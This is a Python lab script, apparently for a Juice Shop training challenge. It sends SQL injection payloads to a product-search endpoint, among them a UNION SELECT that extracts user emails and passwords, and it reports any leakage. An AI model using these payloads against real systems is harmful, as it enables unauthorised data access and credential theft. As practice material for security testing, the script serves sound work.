#!/usr/bin/env python3
"""
juice_challenge_01_sql_injection_search.py — SQL injection on product search.

GET /rest/products/search?q=... is built with an unsafe query. After a normal
search (the baseline), we send SQLi payloads and report the response codes /
any reflected leakage. This is the "SQL Injection" detection pattern.
Run: python3 juice_challenge_01_sql_injection_search.py [--config path/to/juice_config.yaml]
"""
import argparse
import os
import sys

import requests

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import juice_common as jc


def find_config():
    if os.path.exists("juice_config.yaml"):
        return "juice_config.yaml"
    return os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "juice_config.yaml")


def main():
    ap = argparse.ArgumentParser(description="SQL injection on product search")
    ap.add_argument("--config", default=find_config())
    args = ap.parse_args()

    cfg = jc.load_config(args.config)
    base = jc.base_url(cfg)
    tout = jc.timeout(cfg)
    hdrs = jc.consumer_headers(801)

    def search(q):
        r = requests.get(f"{base}/rest/products/search", params={"q": q}, headers=hdrs, timeout=tout)
        return r, jc.count_items(r.json() if r.headers.get("content-type", "").startswith("application/json") else {})

    r, n = search("juice")
    print(f"baseline  search q=juice          -> HTTP {r.status_code}, {n} item(s)")

    payloads = [
        "' OR '1'='1",
        "' OR '1'='1' --",
        "1; SELECT * FROM users --",
        "' UNION SELECT id,email,password,2,3,4,5,6 FROM users --",
    ]
    for p in payloads:
        try:
            r, n = search(p)
        except requests.RequestException as e:
            print(f"sqli      {p!r:45} -> error: {e}")
            continue
        body = r.text[:200]
        leaked = "password" in body.lower() or "juice-sh.op" in body.lower()
        print(f"sqli      {p!r:45} -> HTTP {r.status_code}, {n} item(s), leaked={leaked}")
        if leaked:
            print(f"          body: {body}")
    print("\nDone — SQL injection pattern exercised on /rest/products/search.")


if __name__ == "__main__":
    main()
